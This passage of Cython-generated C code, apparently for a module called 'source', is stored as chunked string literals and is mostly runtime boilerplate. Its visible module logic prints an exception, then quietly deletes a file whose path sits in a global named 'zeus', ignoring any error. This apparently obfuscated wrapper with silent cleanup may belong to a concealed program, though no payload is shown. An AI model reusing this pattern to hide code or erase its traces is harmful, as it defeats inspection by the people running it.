__Pyx_GOTREF(__pyx_t_15);\n        if (PyDict_SetItem(__pyx_d, __pyx_n_s_E, __pyx_t_2) < 0) __PYX_ERR(0, 22, __pyx_L7_except_error)\n        /*try:*/ {\n\n\n          __Pyx_GetModuleGlobalName(__pyx_t_1, __pyx_n_s_E); if (unlikely(!__pyx_t_1)) __PYX_ERR(0, 23, __pyx_L44_error)\n          __Pyx_GOTREF(__pyx_t_1);\n          __pyx_t_6 = __Pyx_PyObject_CallOneArg(__pyx_builtin_print, __pyx_t_1); if (unlikely(!__pyx_t_6)) __PYX_ERR(0, 23, __pyx_L44_error)\n          __Pyx_GOTREF(__pyx_t_6);\n          __Pyx_DECREF(__pyx_t_1); __pyx_t_1 = 0;\n          __Pyx_DECREF(__pyx_t_6); __""pyx_t_6 = 0;\n        }\n\n\n        /*finally:*/ {\n          /*normal exit:*/{\n            if (unlikely(__Pyx_PyObject_DelAttrStr(__pyx_m, __pyx_n_s_E) < 0)) { if (likely(PyErr_ExceptionMatches(PyExc_AttributeError))) PyErr_Clear(); else __PYX_ERR(0, 22, __pyx_L7_except_error) }\n            goto __pyx_L45;\n          }\n          __pyx_L44_error:;\n          /*exception exit:*/{\n            __Pyx_PyThreadState_declare\n            __Pyx_PyThreadState_assign\n            __pyx_t_7 = 0; __pyx_t_8 = 0; __pyx_t_9 = 0; __pyx_t_10 = 0; __pyx_t_12 = 0; __pyx_t_20 = 0;\n            __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n            __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n            if (PY_MAJOR_VERSION >= 3) __Pyx_ExceptionSwap(&__pyx_t_10, &__pyx_t_12, &__pyx_t_20);\n            if ((PY_MAJOR_VERSION < 3) || unlikely(__Pyx_GetException(&__pyx_t_7, &__pyx_t_8, &__pyx_t_9) < 0)) __Pyx_ErrFetch(&__pyx_t_7, &__pyx_t_8, &__pyx_t_9);\n            __Pyx_XGOTREF(__pyx_t_7);\n            __Pyx_XGOTREF(__pyx_t_8);\n            __Pyx_XGOTREF(__pyx_t_9);\n            __Pyx_XGOTREF(__pyx_t_10);\n            __Pyx_XGOTREF(__pyx_t_12);\n            __Pyx_XGOTREF(__pyx_t_20);\n            __pyx_t_17 = __pyx_lineno; __pyx_t_18 = __pyx_clineno; __pyx_t_19 = __pyx_filename;\n            {\n              if (unlikely(__Pyx_PyObject_DelAttrStr(__pyx_m, __pyx_n_s_E) < 0)) { if (likely(PyErr_ExceptionMatches(PyExc_AttributeError))) PyErr_Clear(); else __PYX_ERR(0, 22, __pyx_L49_error) }\n            }\n            if (PY_MAJOR_VERSION >= 3) {\n              __Pyx_XGIVEREF(__pyx_t_10);\n              __Pyx_XGIVEREF(__pyx_t_12);\n              __Pyx_XGIVEREF(__pyx_t_20);\n              __Pyx_ExceptionReset(__pyx_t_10, __pyx_t_12, __pyx_t_20);\n            }\n            __Pyx_XGIVEREF(__pyx_t_7);\n            __Pyx_XGIVEREF(__pyx_t_8);\n            __Pyx_XGIVEREF(__pyx_t_9);\n            __Pyx_ErrRestore(__pyx_t_7, __pyx_t_8, __pyx_t_9);\n            __pyx_t_7 = 0; __pyx_t_8 = 0; __pyx_""t_9 = 0; __pyx_t_10 = 0; __pyx_t_12 = 0; __pyx_t_20 = 0;\n            __pyx_lineno = __pyx_t_17; __pyx_clineno = __pyx_t_18; __pyx_filename = __pyx_t_19;\n            goto __pyx_L7_except_error;\n            __pyx_L49_error:;\n            if (PY_MAJOR_VERSION >= 3) {\n              __Pyx_XGIVEREF(__pyx_t_10);\n              __Pyx_XGIVEREF(__pyx_t_12);\n              __Pyx_XGIVEREF(__pyx_t_20);\n              __Pyx_ExceptionReset(__pyx_t_10, __pyx_t_12, __pyx_t_20);\n            }\n            __Pyx_XDECREF(__pyx_t_7); __pyx_t_7 = 0;\n            __Pyx_XDECREF(__pyx_t_8); __pyx_t_8 = 0;\n            __Pyx_XDECREF(__pyx_t_9); __pyx_t_9 = 0;\n            __pyx_t_10 = 0; __pyx_t_12 = 0; __pyx_t_20 = 0;\n            goto __pyx_L7_except_error;\n          }\n          __pyx_L45:;\n        }\n        __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n        __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n        __Pyx_XDECREF(__pyx_t_15); __pyx_t_15 = 0;\n        goto __pyx_L6_exception_handled;\n      }\n      goto __pyx_L7_except_error;\n      __pyx_L7_except_error:;\n\n\n      __Pyx_XGIVEREF(__pyx_t_3);\n      __Pyx_XGIVEREF(__pyx_t_4);\n      __Pyx_XGIVEREF(__pyx_t_5);\n      __Pyx_ExceptionReset(__pyx_t_3, __pyx_t_4, __pyx_t_5);\n      goto __pyx_L3_error;\n      __pyx_L6_exception_handled:;\n      __Pyx_XGIVEREF(__pyx_t_3);\n      __Pyx_XGIVEREF(__pyx_t_4);\n      __Pyx_XGIVEREF(__pyx_t_5);\n      __Pyx_ExceptionReset(__pyx_t_3, __pyx_t_4, __pyx_t_5);\n      __pyx_L10_try_end:;\n    }\n  }\n\n\n  /*finally:*/ {\n    /*normal exit:*/{\n      {\n        __Pyx_PyThreadState_declare\n        __Pyx_PyThreadState_assign\n        __Pyx_ExceptionSave(&__pyx_t_5, &__pyx_t_4, &__pyx_t_3);\n        __Pyx_XGOTREF(__pyx_t_5);\n        __Pyx_XGOTREF(__pyx_t_4);\n        __Pyx_XGOTREF(__pyx_t_3);\n        /*try:*/ {\n\n\n          __Pyx_GetModuleGlobalName(__pyx_t_15, __pyx_n_s_os); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 26, __pyx_L50_error)\n          __Pyx_GOTREF(__pyx_t_15);\n          __p""yx_t_2 = __Pyx_PyObject_GetAttrStr(__pyx_t_15, __pyx_n_s_path); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 26, __pyx_L50_error)\n          __Pyx_GOTREF(__pyx_t_2);\n          __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n          __pyx_t_15 = __Pyx_PyObject_GetAttrStr(__pyx_t_2, __pyx_n_s_exists); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 26, __pyx_L50_error)\n          __Pyx_GOTREF(__pyx_t_15);\n          __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n          __Pyx_GetModuleGlobalName(__pyx_t_2, __pyx_n_s_zeus); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 26, __pyx_L50_error)\n          __Pyx_GOTREF(__pyx_t_2);\n          __pyx_t_11 = __Pyx_PyObject_CallOneArg(__pyx_t_15, __pyx_t_2); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 26, __pyx_L50_error)\n          __Pyx_GOTREF(__pyx_t_11);\n          __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n          __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n          __pyx_t_13 = __Pyx_PyObject_IsTrue(__pyx_t_11); if (unlikely(__pyx_t_13 < 0)) __PYX_ERR(0, 26, __pyx_L50_error)\n          __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n          if (__pyx_t_13) {\n\n\n            __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_os); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 27, __pyx_L50_error)\n            __Pyx_GOTREF(__pyx_t_11);\n            __pyx_t_2 = __Pyx_PyObject_GetAttrStr(__pyx_t_11, __pyx_n_s_remove); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 27, __pyx_L50_error)\n            __Pyx_GOTREF(__pyx_t_2);\n            __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n            __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_zeus); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 27, __pyx_L50_error)\n            __Pyx_GOTREF(__pyx_t_11);\n            __pyx_t_15 = __Pyx_PyObject_CallOneArg(__pyx_t_2, __pyx_t_11); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 27, __pyx_L50_error)\n            __Pyx_GOTREF(__pyx_t_15);\n            __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n            __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n            __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n""\n\n          }\n\n\n        }\n        __Pyx_XDECREF(__pyx_t_5); __pyx_t_5 = 0;\n        __Pyx_XDECREF(__pyx_t_4); __pyx_t_4 = 0;\n        __Pyx_XDECREF(__pyx_t_3); __pyx_t_3 = 0;\n        goto __pyx_L55_try_end;\n        __pyx_L50_error:;\n        __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n        __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n        __Pyx_XDECREF(__pyx_t_15); __pyx_t_15 = 0;\n        __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n        __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n\n\n        __pyx_t_18 = __Pyx_PyErr_ExceptionMatches(__pyx_builtin_BaseException);\n        if (__pyx_t_18) {\n          __Pyx_ErrRestore(0,0,0);\n          goto __pyx_L51_exception_handled;\n        }\n        goto __pyx_L52_except_error;\n        __pyx_L52_except_error:;\n\n\n        __Pyx_XGIVEREF(__pyx_t_5);\n        __Pyx_XGIVEREF(__pyx_t_4);\n        __Pyx_XGIVEREF(__pyx_t_3);\n        __Pyx_ExceptionReset(__pyx_t_5, __pyx_t_4, __pyx_t_3);\n        goto __pyx_L1_error;\n        __pyx_L51_exception_handled:;\n        __Pyx_XGIVEREF(__pyx_t_5);\n        __Pyx_XGIVEREF(__pyx_t_4);\n        __Pyx_XGIVEREF(__pyx_t_3);\n        __Pyx_ExceptionReset(__pyx_t_5, __pyx_t_4, __pyx_t_3);\n        __pyx_L55_try_end:;\n      }\n      goto __pyx_L4;\n    }\n    __pyx_L3_error:;\n    /*exception exit:*/{\n      __Pyx_PyThreadState_declare\n      __Pyx_PyThreadState_assign\n      __pyx_t_3 = 0; __pyx_t_4 = 0; __pyx_t_5 = 0; __pyx_t_20 = 0; __pyx_t_12 = 0; __pyx_t_10 = 0;\n      __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n      __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n      __Pyx_XDECREF(__pyx_t_15); __pyx_t_15 = 0;\n      __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n      __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n      if (PY_MAJOR_VERSION >= 3) __Pyx_ExceptionSwap(&__pyx_t_20, &__pyx_t_12, &__pyx_t_10);\n      if ((PY_MAJOR_VERSION < 3) || unlikely(__Pyx_GetException(&__pyx_t_3, &__pyx_t_4, &__pyx_t_5) < 0)) __Pyx_ErrFetch(&__pyx_t_3, &__pyx_t_4, &__pyx_t_5);\n      __Pyx_XGOTREF(__pyx_t_3)"";\n      __Pyx_XGOTREF(__pyx_t_4);\n      __Pyx_XGOTREF(__pyx_t_5);\n      __Pyx_XGOTREF(__pyx_t_20);\n      __Pyx_XGOTREF(__pyx_t_12);\n      __Pyx_XGOTREF(__pyx_t_10);\n      __pyx_t_18 = __pyx_lineno; __pyx_t_17 = __pyx_clineno; __pyx_t_21 = __pyx_filename;\n      {\n        {\n          __Pyx_PyThreadState_declare\n          __Pyx_PyThreadState_assign\n          __Pyx_ExceptionSave(&__pyx_t_9, &__pyx_t_8, &__pyx_t_7);\n          __Pyx_XGOTREF(__pyx_t_9);\n          __Pyx_XGOTREF(__pyx_t_8);\n          __Pyx_XGOTREF(__pyx_t_7);\n          /*try:*/ {\n\n\n            __Pyx_GetModuleGlobalName(__pyx_t_15, __pyx_n_s_os); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 26, __pyx_L59_error)\n            __Pyx_GOTREF(__pyx_t_15);\n            __pyx_t_11 = __Pyx_PyObject_GetAttrStr(__pyx_t_15, __pyx_n_s_path); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 26, __pyx_L59_error)\n            __Pyx_GOTREF(__pyx_t_11);\n            __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n            __pyx_t_15 = __Pyx_PyObject_GetAttrStr(__pyx_t_11, __pyx_n_s_exists); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 26, __pyx_L59_error)\n            __Pyx_GOTREF(__pyx_t_15);\n            __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n            __Pyx_GetModuleGlobalName(__pyx_t_11, __pyx_n_s_zeus); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 26, __pyx_L59_error)\n            __Pyx_GOTREF(__pyx_t_11);\n            __pyx_t_2 = __Pyx_PyObject_CallOneArg(__pyx_t_15, __pyx_t_11); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 26, __pyx_L59_error)\n            __Pyx_GOTREF(__pyx_t_2);\n            __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n            __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n            __pyx_t_13 = __Pyx_PyObject_IsTrue(__pyx_t_2); if (unlikely(__pyx_t_13 < 0)) __PYX_ERR(0, 26, __pyx_L59_error)\n            __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n            if (__pyx_t_13) {\n\n\n              __Pyx_GetModuleGlobalName(__pyx_t_2, __pyx_n_s_os); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 27, __pyx_L59_error)\n     ""         __Pyx_GOTREF(__pyx_t_2);\n              __pyx_t_11 = __Pyx_PyObject_GetAttrStr(__pyx_t_2, __pyx_n_s_remove); if (unlikely(!__pyx_t_11)) __PYX_ERR(0, 27, __pyx_L59_error)\n              __Pyx_GOTREF(__pyx_t_11);\n              __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n              __Pyx_GetModuleGlobalName(__pyx_t_2, __pyx_n_s_zeus); if (unlikely(!__pyx_t_2)) __PYX_ERR(0, 27, __pyx_L59_error)\n              __Pyx_GOTREF(__pyx_t_2);\n              __pyx_t_15 = __Pyx_PyObject_CallOneArg(__pyx_t_11, __pyx_t_2); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 27, __pyx_L59_error)\n              __Pyx_GOTREF(__pyx_t_15);\n              __Pyx_DECREF(__pyx_t_11); __pyx_t_11 = 0;\n              __Pyx_DECREF(__pyx_t_2); __pyx_t_2 = 0;\n              __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n\n\n            }\n\n\n          }\n          __Pyx_XDECREF(__pyx_t_9); __pyx_t_9 = 0;\n          __Pyx_XDECREF(__pyx_t_8); __pyx_t_8 = 0;\n          __Pyx_XDECREF(__pyx_t_7); __pyx_t_7 = 0;\n          goto __pyx_L64_try_end;\n          __pyx_L59_error:;\n          __Pyx_XDECREF(__pyx_t_1); __pyx_t_1 = 0;\n          __Pyx_XDECREF(__pyx_t_11); __pyx_t_11 = 0;\n          __Pyx_XDECREF(__pyx_t_15); __pyx_t_15 = 0;\n          __Pyx_XDECREF(__pyx_t_2); __pyx_t_2 = 0;\n          __Pyx_XDECREF(__pyx_t_6); __pyx_t_6 = 0;\n\n\n          __pyx_t_22 = __Pyx_PyErr_ExceptionMatches(__pyx_builtin_BaseException);\n          if (__pyx_t_22) {\n            __Pyx_ErrRestore(0,0,0);\n            goto __pyx_L60_exception_handled;\n          }\n          goto __pyx_L61_except_error;\n          __pyx_L61_except_error:;\n\n\n          __Pyx_XGIVEREF(__pyx_t_9);\n          __Pyx_XGIVEREF(__pyx_t_8);\n          __Pyx_XGIVEREF(__pyx_t_7);\n          __Pyx_ExceptionReset(__pyx_t_9, __pyx_t_8, __pyx_t_7);\n          goto __pyx_L58_error;\n          __pyx_L60_exception_handled:;\n          __Pyx_XGIVEREF(__pyx_t_9);\n          __Pyx_XGIVEREF(__pyx_t_8);\n          __Pyx_XGIVEREF(__pyx_t_7);\n          __Pyx_Exceptio""nReset(__pyx_t_9, __pyx_t_8, __pyx_t_7);\n          __pyx_L64_try_end:;\n        }\n      }\n      if (PY_MAJOR_VERSION >= 3) {\n        __Pyx_XGIVEREF(__pyx_t_20);\n        __Pyx_XGIVEREF(__pyx_t_12);\n        __Pyx_XGIVEREF(__pyx_t_10);\n        __Pyx_ExceptionReset(__pyx_t_20, __pyx_t_12, __pyx_t_10);\n      }\n      __Pyx_XGIVEREF(__pyx_t_3);\n      __Pyx_XGIVEREF(__pyx_t_4);\n      __Pyx_XGIVEREF(__pyx_t_5);\n      __Pyx_ErrRestore(__pyx_t_3, __pyx_t_4, __pyx_t_5);\n      __pyx_t_3 = 0; __pyx_t_4 = 0; __pyx_t_5 = 0; __pyx_t_20 = 0; __pyx_t_12 = 0; __pyx_t_10 = 0;\n      __pyx_lineno = __pyx_t_18; __pyx_clineno = __pyx_t_17; __pyx_filename = __pyx_t_21;\n      goto __pyx_L1_error;\n      __pyx_L58_error:;\n      if (PY_MAJOR_VERSION >= 3) {\n        __Pyx_XGIVEREF(__pyx_t_20);\n        __Pyx_XGIVEREF(__pyx_t_12);\n        __Pyx_XGIVEREF(__pyx_t_10);\n        __Pyx_ExceptionReset(__pyx_t_20, __pyx_t_12, __pyx_t_10);\n      }\n      __Pyx_XDECREF(__pyx_t_3); __pyx_t_3 = 0;\n      __Pyx_XDECREF(__pyx_t_4); __pyx_t_4 = 0;\n      __Pyx_XDECREF(__pyx_t_5); __pyx_t_5 = 0;\n      __pyx_t_20 = 0; __pyx_t_12 = 0; __pyx_t_10 = 0;\n      goto __pyx_L1_error;\n    }\n    __pyx_L4:;\n  }\n\n\n  __pyx_t_15 = __Pyx_PyDict_NewPresized(0); if (unlikely(!__pyx_t_15)) __PYX_ERR(0, 4, __pyx_L1_error)\n  __Pyx_GOTREF(__pyx_t_15);\n  if (PyDict_SetItem(__pyx_d, __pyx_n_s_test, __pyx_t_15) < 0) __PYX_ERR(0, 4, __pyx_L1_error)\n  __Pyx_DECREF(__pyx_t_15); __pyx_t_15 = 0;\n\n  /*--- Wrapped vars code ---*/\n\n  goto __pyx_L0;\n  __pyx_L1_error:;\n  __Pyx_XDECREF(__pyx_t_1);\n  __Pyx_XDECREF(__pyx_t_2);\n  __Pyx_XDECREF(__pyx_t_6);\n  __Pyx_XDECREF(__pyx_t_11);\n  __Pyx_XDECREF(__pyx_t_15);\n  if (__pyx_m) {\n    if (__pyx_d) {\n      __Pyx_AddTraceback(\"init source\", __pyx_clineno, __pyx_lineno, __pyx_filename);\n    }\n    Py_CLEAR(__pyx_m);\n  } else if (!PyErr_Occurred()) {\n    PyErr_SetString(PyExc_ImportError, \"init source\");\n  }\n  __pyx_L0:;\n  __Pyx_RefNannyFinishContext();""\n  #if CYTHON_PEP489_MULTI_PHASE_INIT\n  return (__pyx_m != NULL) ? 0 : -1;\n  #elif PY_MAJOR_VERSION >= 3\n  return __pyx_m;\n  #else\n  return;\n  #endif\n}\n\n/* --- Runtime support code --- */\n/* Refnanny */\n#if CYTHON_REFNANNY\nstatic __Pyx_RefNannyAPIStruct *__Pyx_RefNannyImportAPI(const char *modname) {\n    PyObject *m = NULL, *p = NULL;\n    void *r = NULL;\n    m = PyImport_ImportModule(modname);\n    if (!m) goto end;\n    p = PyObject_GetAttrString(m, \"RefNannyAPI\");\n    if (!p) goto end;\n    r = PyLong_AsVoidPtr(p);\nend:\n    Py_XDECREF(p);\n    Py_XDECREF(m);\n    return (__Pyx_RefNannyAPIStruct *)r;\n}\n#endif\n\n/* PyObjectGetAttrStr */\n#if CYTHON_USE_TYPE_SLOTS\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_GetAttrStr(PyObject* obj, PyObject* attr_name) {\n    PyTypeObject* tp = Py_TYPE(obj);\n    if (likely(tp->tp_getattro))\n        return tp->tp_getattro(obj, attr_name);\n#if PY_MAJOR_VERSION < 3\n    if (likely(tp->tp_getattr))\n        return tp->tp_getattr(obj, PyString_AS_STRING(attr_name));\n#endif\n    return PyObject_GetAttr(obj, attr_name);\n}\n#endif\n\n/* GetBuiltinName */\nstatic PyObject *__Pyx_GetBuiltinName(PyObject *name) {\n    PyObject* result = __Pyx_PyObject_GetAttrStr(__pyx_b, name);\n    if (unlikely(!result)) {\n        PyErr_Format(PyExc_NameError,\n#if PY_MAJOR_VERSION >= 3\n            \"name '%U' is not defined\", name);\n#else\n            \"name '%.200s' is not defined\", PyString_AS_STRING(name));\n#endif\n    }\n    return result;\n}\n\n/* Import */\nstatic PyObject *__Pyx_Import(PyObject *name, PyObject *from_list, int level) {\n    PyObject *empty_list = 0;\n    PyObject *module = 0;\n    PyObject *global_dict = 0;\n    PyObject *empty_dict = 0;\n    PyObject *list;\n    #if PY_MAJOR_VERSION < 3\n    PyObject *py_import;\n    py_import = __Pyx_PyObject_GetAttrStr(__pyx_b, __pyx_n_s_import);\n    if (!py_import)\n        goto bad;\n    #endif\n    if (from_list)\n        list = from_list;\n    else {\n     ""   empty_list = PyList_New(0);\n        if (!empty_list)\n            goto bad;\n        list = empty_list;\n    }\n    global_dict = PyModule_GetDict(__pyx_m);\n    if (!global_dict)\n        goto bad;\n    empty_dict = PyDict_New();\n    if (!empty_dict)\n        goto bad;\n    {\n        #if PY_MAJOR_VERSION >= 3\n        if (level == -1) {\n            if ((1) && (strchr(__Pyx_MODULE_NAME, '.'))) {\n                module = PyImport_ImportModuleLevelObject(\n                    name, global_dict, empty_dict, list, 1);\n                if (!module) {\n                    if (!PyErr_ExceptionMatches(PyExc_ImportError))\n                        goto bad;\n                    PyErr_Clear();\n                }\n            }\n            level = 0;\n        }\n        #endif\n        if (!module) {\n            #if PY_MAJOR_VERSION < 3\n            PyObject *py_level = PyInt_FromLong(level);\n            if (!py_level)\n                goto bad;\n            module = PyObject_CallFunctionObjArgs(py_import,\n                name, global_dict, empty_dict, list, py_level, (PyObject *)NULL);\n            Py_DECREF(py_level);\n            #else\n            module = PyImport_ImportModuleLevelObject(\n                name, global_dict, empty_dict, list, level);\n            #endif\n        }\n    }\nbad:\n    #if PY_MAJOR_VERSION < 3\n    Py_XDECREF(py_import);\n    #endif\n    Py_XDECREF(empty_list);\n    Py_XDECREF(empty_dict);\n    return module;\n}\n\n/* decode_c_bytes */\nstatic CYTHON_INLINE PyObject* __Pyx_decode_c_bytes(\n         const char* cstring, Py_ssize_t length, Py_ssize_t start, Py_ssize_t stop,\n         const char* encoding, const char* errors,\n         PyObject* (*decode_func)(const char *s, Py_ssize_t size, const char *errors)) {\n    if (unlikely((start < 0) | (stop < 0))) {\n        if (start < 0) {\n            start += length;\n            if (start < 0)\n                start = 0;\n        }\n        if (stop < 0)\n            stop += length;""\n    }\n    if (stop > length)\n        stop = length;\n    if (unlikely(stop <= start))\n        return __Pyx_NewRef(__pyx_empty_unicode);\n    length = stop - start;\n    cstring += start;\n    if (decode_func) {\n        return decode_func(cstring, length, errors);\n    } else {\n        return PyUnicode_Decode(cstring, length, encoding, errors);\n    }\n}\n\n/* PyCFunctionFastCall */\n#if CYTHON_FAST_PYCCALL\nstatic CYTHON_INLINE PyObject * __Pyx_PyCFunction_FastCall(PyObject *func_obj, PyObject **args, Py_ssize_t nargs) {\n    PyCFunctionObject *func = (PyCFunctionObject*)func_obj;\n    PyCFunction meth = PyCFunction_GET_FUNCTION(func);\n    PyObject *self = PyCFunction_GET_SELF(func);\n    int flags = PyCFunction_GET_FLAGS(func);\n    assert(PyCFunction_Check(func));\n    assert(METH_FASTCALL == (flags & ~(METH_CLASS | METH_STATIC | METH_COEXIST | METH_KEYWORDS | METH_STACKLESS)));\n    assert(nargs >= 0);\n    assert(nargs == 0 || args != NULL);\n    /* _PyCFunction_FastCallDict() must not be called with an exception set,\n       because it may clear it (directly or indirectly) and so the\n       caller loses its exception */\n    assert(!PyErr_Occurred());\n    if ((PY_VERSION_HEX < 0x030700A0) || unlikely(flags & METH_KEYWORDS)) {\n        return (*((__Pyx_PyCFunctionFastWithKeywords)(void*)meth)) (self, args, nargs, NULL);\n    } else {\n        return (*((__Pyx_PyCFunctionFast)(void*)meth)) (self, args, nargs);\n    }\n}\n#endif\n\n/* PyFunctionFastCall */\n#if CYTHON_FAST_PYCALL\nstatic PyObject* __Pyx_PyFunction_FastCallNoKw(PyCodeObject *co, PyObject **args, Py_ssize_t na,\n                                               PyObject *globals) {\n    PyFrameObject *f;\n    PyThreadState *tstate = __Pyx_PyThreadState_Current;\n    PyObject **fastlocals;\n    Py_ssize_t i;\n    PyObject *result;\n    assert(globals != NULL);\n    /* XXX Perhaps we should create a specialized\n       PyFrame_New() that doesn't take locals, but does\n       take builtins witho""ut sanity checking them.\n       */\n    assert(tstate != NULL);\n    f = PyFrame_New(tstate, co, globals, NULL);\n    if (f == NULL) {\n        return NULL;\n    }\n    fastlocals = __Pyx_PyFrame_GetLocalsplus(f);\n    for (i = 0; i < na; i++) {\n        Py_INCREF(*args);\n        fastlocals[i] = *args++;\n    }\n    result = PyEval_EvalFrameEx(f,0);\n    ++tstate->recursion_depth;\n    Py_DECREF(f);\n    --tstate->recursion_depth;\n    return result;\n}\n#if 1 || PY_VERSION_HEX < 0x030600B1\nstatic PyObject *__Pyx_PyFunction_FastCallDict(PyObject *func, PyObject **args, Py_ssize_t nargs, PyObject *kwargs) {\n    PyCodeObject *co = (PyCodeObject *)PyFunction_GET_CODE(func);\n    PyObject *globals = PyFunction_GET_GLOBALS(func);\n    PyObject *argdefs = PyFunction_GET_DEFAULTS(func);\n    PyObject *closure;\n#if PY_MAJOR_VERSION >= 3\n    PyObject *kwdefs;\n#endif\n    PyObject *kwtuple, **k;\n    PyObject **d;\n    Py_ssize_t nd;\n    Py_ssize_t nk;\n    PyObject *result;\n    assert(kwargs == NULL || PyDict_Check(kwargs));\n    nk = kwargs ? PyDict_Size(kwargs) : 0;\n    if (Py_EnterRecursiveCall((char*)\" while calling a Python object\")) {\n        return NULL;\n    }\n    if (\n#if PY_MAJOR_VERSION >= 3\n            co->co_kwonlyargcount == 0 &&\n#endif\n            likely(kwargs == NULL || nk == 0) &&\n            co->co_flags == (CO_OPTIMIZED | CO_NEWLOCALS | CO_NOFREE)) {\n        if (argdefs == NULL && co->co_argcount == nargs) {\n            result = __Pyx_PyFunction_FastCallNoKw(co, args, nargs, globals);\n            goto done;\n        }\n        else if (nargs == 0 && argdefs != NULL\n                 && co->co_argcount == Py_SIZE(argdefs)) {\n            /* function called with no arguments, but all parameters have\n               a default value: use default values as arguments .*/\n            args = &PyTuple_GET_ITEM(argdefs, 0);\n            result =__Pyx_PyFunction_FastCallNoKw(co, args, Py_SIZE(argdefs), globals);\n            goto done;\n      ""  }\n    }\n    if (kwargs != NULL) {\n        Py_ssize_t pos, i;\n        kwtuple = PyTuple_New(2 * nk);\n        if (kwtuple == NULL) {\n            result = NULL;\n            goto done;\n        }\n        k = &PyTuple_GET_ITEM(kwtuple, 0);\n        pos = i = 0;\n        while (PyDict_Next(kwargs, &pos, &k[i], &k[i+1])) {\n            Py_INCREF(k[i]);\n            Py_INCREF(k[i+1]);\n            i += 2;\n        }\n        nk = i / 2;\n    }\n    else {\n        kwtuple = NULL;\n        k = NULL;\n    }\n    closure = PyFunction_GET_CLOSURE(func);\n#if PY_MAJOR_VERSION >= 3\n    kwdefs = PyFunction_GET_KW_DEFAULTS(func);\n#endif\n    if (argdefs != NULL) {\n        d = &PyTuple_GET_ITEM(argdefs, 0);\n        nd = Py_SIZE(argdefs);\n    }\n    else {\n        d = NULL;\n        nd = 0;\n    }\n#if PY_MAJOR_VERSION >= 3\n    result = PyEval_EvalCodeEx((PyObject*)co, globals, (PyObject *)NULL,\n                               args, (int)nargs,\n                               k, (int)nk,\n                               d, (int)nd, kwdefs, closure);\n#else\n    result = PyEval_EvalCodeEx(co, globals, (PyObject *)NULL,\n                               args, (int)nargs,\n                               k, (int)nk,\n                               d, (int)nd, closure);\n#endif\n    Py_XDECREF(kwtuple);\ndone:\n    Py_LeaveRecursiveCall();\n    return result;\n}\n#endif\n#endif\n\n/* PyObjectCall */\n#if CYTHON_COMPILING_IN_CPYTHON\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_Call(PyObject *func, PyObject *arg, PyObject *kw) {\n    PyObject *result;\n    ternaryfunc call = Py_TYPE(func)->tp_call;\n    if (unlikely(!call))\n        return PyObject_Call(func, arg, kw);\n    if (unlikely(Py_EnterRecursiveCall((char*)\" while calling a Python object\")))\n        return NULL;\n    result = (*call)(func, arg, kw);\n    Py_LeaveRecursiveCall();\n    if (unlikely(!result) && unlikely(!PyErr_Occurred())) {\n        PyErr_SetString(\n            PyExc_SystemError,\n            ""\"NULL result without error in PyObject_Call\");\n    }\n    return result;\n}\n#endif\n\n/* PyObjectCallMethO */\n#if CYTHON_COMPILING_IN_CPYTHON\nstatic CYTHON_INLINE PyObject* __Pyx_PyObject_CallMethO(PyObject *func, PyObject *arg) {\n    PyObject *self, *result;\n    PyCFunction cfunc;\n    cfunc = PyCFunction_GET_FUNCTION(func);\n    self = PyCFunction_GET_SELF(func);\n    if (unlikely(Py_EnterRecursiveCall((char*)\" while calling a Python object\")))\n        return NULL;\n    result = cfunc(self, arg);\n    Py_LeaveRecursiveCall();\n    if (unlikely(!result) && unlikely(!PyErr_Occurred())) {\n        PyErr_SetString(\n            PyExc_SystemError,\n            \"NULL result without error in PyObject_Call\");\n    }\n    return result;\n}\n#endif\n\n/* PyObjectCallOneArg */\n#if CYTHON_COMPILING_IN_CPYTHON\nstatic PyObject* __Pyx__PyObject_CallOneArg(PyObject *func, PyObject *arg) {\n    PyObject *result;\n    PyObject *args = PyTuple_New(1);\n    if 